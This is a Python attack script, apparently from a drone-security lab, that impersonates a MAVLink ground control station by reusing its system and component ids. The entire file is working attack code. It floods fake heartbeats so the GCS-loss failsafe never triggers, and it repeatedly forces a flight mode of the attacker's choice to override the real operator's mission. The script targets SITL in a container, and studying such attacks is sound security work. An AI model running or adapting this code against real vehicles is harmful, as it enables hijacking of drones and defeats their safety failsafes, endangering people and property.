#!/usr/bin/env python3
"""Attack 4 - GCS impersonation (a second ground station the drone can't tell apart).

Threat: availability / safety logic. The attacker uses the *exact same* identity
as the real operator - sysid 255, compid 190 - and transmits its own heartbeats
and mode commands. On the link there are now two GCS sources with identical ids;
the vehicle has no way to distinguish them, so whichever command arrives last
wins. The result is a tug-of-war: the real operator commands one mode, the
attacker forces another, and the drone's mode flaps.

What we do:
  * flood GCS heartbeats (so any "GCS lost" failsafe never triggers - the link
    looks healthy to the autopilot), and
  * repeatedly force a mode of our choosing (default LOITER) to override the
    real operator's AUTO mission.

Proof of effect: the vehicle's HEARTBEAT keeps snapping back to the attacker's
mode. In the pcap you see two sources - 255:190 @ the real GCS IP and 255:190 @
the attacker IP - sending into the same session: identical ids, different
senders. Nothing on the link proves which one is the operator.

Run inside the attacker container (on linknet). Best run *while* gcs.py is
flying the mission, so the two stations visibly fight.
"""
import argparse
import sys
import threading
import time

from pymavlink import mavutil

M = mavutil.mavlink
VEHICLE = 1
COPTER_MODES = {0: "STABILIZE", 3: "AUTO", 4: "GUIDED", 5: "LOITER", 6: "RTL", 9: "LAND"}
MODE_NUM = {v: k for k, v in COPTER_MODES.items()}


def log(msg):
    print(f"[attack4 {time.strftime('%H:%M:%S')}] {msg}", flush=True)


class Impersonator:
    """Transmits as sysid 255/190 - the same identity as the legitimate GCS."""

    def __init__(self, conn="mcast:"):
        self.m = mavutil.mavlink_connection(conn, source_system=255,
                                            source_component=190,
                                            dialect="ardupilotmega")
        self.lock = threading.Lock()
        self.alive = True

    def _send(self, fn, *args):
        with self.lock:
            fn(*args)

    def flood_heartbeats(self, hz=4):
        """Keep the link looking 'healthy' to the autopilot (masks GCS-loss)."""
        while self.alive:
            self._send(self.m.mav.heartbeat_send, M.MAV_TYPE_GCS,
                       M.MAV_AUTOPILOT_INVALID, 0, 0, 0)
            time.sleep(1.0 / hz)

    def force_mode(self, name):
        self._send(self.m.mav.command_long_send, VEHICLE, 1,
                   M.MAV_CMD_DO_SET_MODE, 0, M.MAV_MODE_FLAG_CUSTOM_MODE_ENABLED,
                   MODE_NUM[name], 0, 0, 0, 0, 0)

    def recv(self, types=None, timeout=1.0):
        end = time.time() + timeout
        while time.time() < end:
            with self.lock:
                msg = self.m.recv_match(type=types, blocking=True,
                                        timeout=max(0.05, end - time.time()))
            if msg is None:
                return None
            if msg.get_srcSystem() == VEHICLE and msg.get_type() != "BAD_DATA":
                return msg
        return None


def main():
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--conn", default="mcast:")
    ap.add_argument("--mode", default="LOITER", choices=list(MODE_NUM),
                    help="mode the attacker repeatedly forces")
    ap.add_argument("--duration", type=int, default=40, help="seconds to run the fight")
    ap.add_argument("--hz", type=float, default=2.0, help="how often to re-assert the mode")
    a = ap.parse_args()

    imp = Impersonator(a.conn)
    threading.Thread(target=imp.flood_heartbeats, daemon=True).start()
    log("impersonating GCS sysid 255 / compid 190 - flooding heartbeats")

    if not imp.recv("HEARTBEAT", timeout=30):
        sys.exit("no vehicle heartbeat - is SITL up?")

    log(f"forcing mode {a.mode} every {1/a.hz:.1f}s for {a.duration}s "
        f"(if the real GCS is flying AUTO, watch them fight)")
    end = time.time() + a.duration
    flaps = 0
    last = None
    forced_seen = False
    while time.time() < end:
        imp.force_mode(a.mode)
        time.sleep(1.0 / a.hz)
        hb = imp.recv("HEARTBEAT", timeout=1)
        if hb and hb.get_srcComponent() == 1:
            mode = COPTER_MODES.get(hb.custom_mode, str(hb.custom_mode))
            if mode != last:
                log(f"  vehicle mode is now {mode}")
                if last is not None:
                    flaps += 1
                last = mode
            if mode == a.mode:
                forced_seen = True

    imp.alive = False
    log(f"observed {flaps} mode change(s); vehicle ended in {last}")
    log("RESULT: " + ("SUCCESS - the drone accepted the impostor's mode "
                      "(identical to the real GCS id, indistinguishable on the link)"
                      if forced_seen else
                      "forced mode not confirmed (run while the real GCS flies, check timing)"))
    sys.exit(0 if forced_seen else 2)


if __name__ == "__main__":
    main()
